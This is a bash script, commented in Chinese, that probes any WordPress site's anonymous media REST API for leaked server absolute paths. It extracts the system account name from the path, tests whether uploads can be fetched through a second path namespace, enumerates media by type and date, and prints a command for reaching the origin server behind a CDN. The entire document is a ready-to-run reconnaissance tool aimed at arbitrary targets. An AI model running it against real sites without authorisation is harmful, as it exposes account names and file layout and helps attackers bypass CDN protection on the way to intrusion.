#!/usr/bin/env bash
# WordPress media REST 绝对路径泄露 + 第二命名空间验证（只读，匿名）
# usage: bash wp_media_abspath_leak.sh https://www.example.com
set -u
TARGET="${1:-https://TARGET}"; TARGET="${TARGET%/}"
OUT="media_leak_out"; mkdir -p "$OUT"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36'

echo "== [0] 基线：匿名可读性与总量 =="
curl -sS -k --noproxy '*' -A "$UA" -D "$OUT/h0.txt" \
  "$TARGET/wp-json/wp/v2/media?per_page=1" -o "$OUT/media_one.json"
grep -iE '^(HTTP/|X-WP-Total|X-WP-TotalPages|content-type|content-length)' "$OUT/h0.txt"

echo "== [1] 判据：source_url / guid 是否为服务器绝对路径 =="
python3 - "$OUT/media_one.json" <<'PY'
import json,sys,re
try:
    d=json.load(open(sys.argv[1]))
except Exception as e:
    print("JSON_PARSE_FAIL",e); sys.exit(0)
if not isinstance(d,list) or not d:
    print("NOT_A_LIST_OR_EMPTY",type(d)); sys.exit(0)
m=d[0]
su=m.get("source_url") or ""
gu=(m.get("guid") or {}).get("rendered","")
print("source_url :",su)
print("guid       :",gu)
print("id         :",m.get("id"))
print("media_type :",m.get("media_type"),"mime:",m.get("mime_type"))
rel = ""
if su.startswith("/") and not su.startswith("//"):
    rel = su
elif gu.startswith("/") and not gu.startswith("//"):
    rel = gu
if rel:
    print("LEAK_ABSPATH:",rel)
    # 前缀即 docroot 子路径 + 系统账号名，例：/home/imabh -> acct=imabh
    m2=re.match(r"^/([^/]+)/([^/]+)/",rel)
    if m2: print("PREFIX_ACCOUNT:",m2.group(2))
    open("media_leak_out/abspath.txt","w").write(rel)
else:
    print("NO_ABSPATH_LEAK -> upload_url_path 未配置为绝对路径，本条不成立，止损")
PY

echo "== [2] 第二命名空间：/home/<user>/... 是否可直接取回文件 =="
REL="$(cat "$OUT/abspath.txt" 2>/dev/null || true)"
if [ -n "${REL:-}" ]; then
  BASE="${REL#/*/}"                      # 2026/11/xxx.gif
  curl -sS -k --noproxy '*' -A "$UA" -D- "$TARGET$REL"                  -o "$OUT/a.bin" | head -n 6
  curl -sS -k --noproxy '*' -A "$UA" -D- "$TARGET/wp-content/uploads/$BASE" -o "$OUT/b.bin" | head -n 6
  md5sum "$OUT/a.bin" "$OUT/b.bin"
  echo "-- 两个 md5 相同 => 同一物理目录，双命名空间成立 --"
else
  echo "skip: no abspath captured"
fi

echo "== [3] 按参数切片（text 类型 / 父文章 / 时间窗）=="
curl -sS -k --noproxy '*' -A "$UA" -D- "$TARGET/wp-json/wp/v2/media?media_type=text&per_page=10" -o "$OUT/text.json" | grep -iE '^(HTTP/|X-WP-Total)'
curl -sS -k --noproxy '*' -A "$UA" -D- "$TARGET/wp-json/wp/v2/media?after=2026-01-01T00:00:00&per_page=10" -o "$OUT/after.json" | grep -iE '^(HTTP/|X-WP-Total)'

echo "== [4] 源站直连复核（绕 CDN，防缓存假阳性）=="
echo "curl -sS -k --noproxy '*' -H 'Host: <DOMAIN>' 'http://<SOURCE_IP>/wp-json/wp/v2/media?per_page=1' -D-"
